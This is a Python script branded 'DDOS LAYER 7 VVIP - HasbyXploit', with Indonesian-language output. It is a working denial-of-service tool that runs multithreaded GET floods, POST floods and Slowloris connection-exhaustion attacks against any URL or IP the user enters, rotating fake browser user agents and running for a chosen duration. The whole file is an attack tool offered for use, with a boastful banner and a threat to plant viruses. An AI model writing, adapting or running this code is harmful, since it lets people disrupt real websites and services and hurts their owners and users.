#!/usr/bin/env python3
# ==================================================
# 🔥 DDOS LAYER 7 VVIP - HASBYXPLOIT EDITION 🔥
# ==================================================
# Mode: GET / POST / HEAD / SLOWLORIS / MULTI-THREAD
# Dibuat Khusus VVIP | Stabil & Cepat
# ==================================================

import requests, threading, random, time, socket, ssl
from concurrent.futures import ThreadPoolExecutor
from colorama import Fore, init

init(autoreset=True)

# === LOGO VVIP ===
def logo():
    print(Fore.BLUE + """
    ██████╗ ██████╗ ███████╗      ██╗      █████╗ ██████╗  ██████╗ 
    ██╔══██╗██╔══██╗██╔════╝      ██║     ██╔══██╗██╔══██╗██╔════╝ 
    ██║  ██║██║  ██║█████╗        ██║     ███████║██████╔╝██║  ███╗
    ██║  ██║██║  ██║██╔══╝        ██║     ██╔══██║██╔══██╗██║   ██║
    ██████╔╝██████╔╝██║           ███████╗██║  ██║██║  ██║╚██████╔╝
    ╚═════╝ ╚═════╝ ╚═╝           ╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝ 
  
            🔥 L A Y E R   7   V V I P 🔥
               H A S B Y X P L O I T 👑😈
            BUATAN HACKED BY HASBYXPLOIT🖕🖕
                 W L E E E E🖕🖕😈🔥🖕
  deskripsi            🤪🤪🤪🤪🤪
 PEMBUAT/PENGEMBANG:HACKED HASBYXPLOIT 🖕🖕🔥😈😈
                W A R N I N G ☢️️⚠️⚠️
      BERANI BERMACAM² AKAN DI TANAM KAN VIRUS
              
    ==================================================
    """)

# === USER AGENT ACAK ===
UA = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 13_5) AppleWebKit/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X)",
    "Mozilla/5.0 (Windows NT 10.0; rv:120.0) Gecko/20100101 Firefox/120.0"
]

# === METODE GET FLOOD ===
def get_flood(url):
    while True:
        try:
            h = {"User-Agent": random.choice(UA), "Connection": "keep-alive"}
            res = requests.get(url, headers=h, timeout=2, allow_redirects=False)
            print(Fore.GREEN + f"✅ GET | Status: {res.status_code} | {url}")
        except:
            print(Fore.RED + f"❌ GET | Gagal | {url}")

# === METODE POST FLOOD ===
def post_flood(url):
    while True:
        try:
            h = {"User-Agent": random.choice(UA), "Content-Type": "application/x-www-form-urlencoded"}
            data = {"id": random.randint(1,999999), "act": "load"}
            res = requests.post(url, headers=h, data=data, timeout=2)
            print(Fore.YELLOW + f"📤 POST | Terkirim | {url}")
        except:
            print(Fore.RED + f"❌ POST | Gagal | {url}")

# === METODE SLOWLORIS ===
def slowloris(target, port=80):
    while True:
        try:
            s = socket.create_connection((target, port), timeout=2)
            s.send(f"GET /?{random.randint(1,9999)} HTTP/1.1\r\n".encode())
            s.send(f"Host: {target}\r\n".encode())
            s.send(f"User-Agent: {random.choice(UA)}\r\n".encode())
            s.send("Connection: keep-alive\r\n".encode())
            s.send("X-Random: {}\r\n\r\n".format(random.random()).encode())
            time.sleep(10)
            print(Fore.CYAN + f"🐢 Slowloris | Terhubung | {target}")
        except:
            continue

# === MENU UTAMA ===
def main():
    logo()
    print(Fore.MAGENTA + "\n[ VVIP MODE AKTIF - HASBYXPLOIT ]\n")
    target = input("🔗 URL / IP Target: ").strip()
    mode = input("⚔️ Mode [GET/POST/SLOW]: ").upper().strip()
    thread = int(input("🧵 Jumlah Thread: "))
    durasi = int(input("⏱️ Durasi (detik): "))

    print(Fore.GREEN + f"\n🚀 Menyerang: {target} | Mode: {mode} | Waktu: {durasi}s\n")
    mulai = time.time()

    if mode == "GET":
        with ThreadPoolExecutor(max_workers=thread) as ek:
            while time.time() - mulai < durasi:
                ek.submit(get_flood, target)
    elif mode == "POST":
        with ThreadPoolExecutor(max_workers=thread) as ek:
            while time.time() - mulai < durasi:
                ek.submit(post_flood, target)
    elif mode == "SLOW":
        ip = target.replace("http://","").replace("https://","").split("/")[0]
        with ThreadPoolExecutor(max_workers=thread) as ek:
            while time.time() - mulai < durasi:
                ek.submit(slowloris, ip)
    else:
        print(Fore.RED + "❌ Mode salah!")
        return

    print(Fore.MAGENTA + "\n✅ Serangan selesai! HACKED HasbyXploit selalu berjaya 😈")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(Fore.RED + "\n🛑 Dihentikan oleh pengguna!")
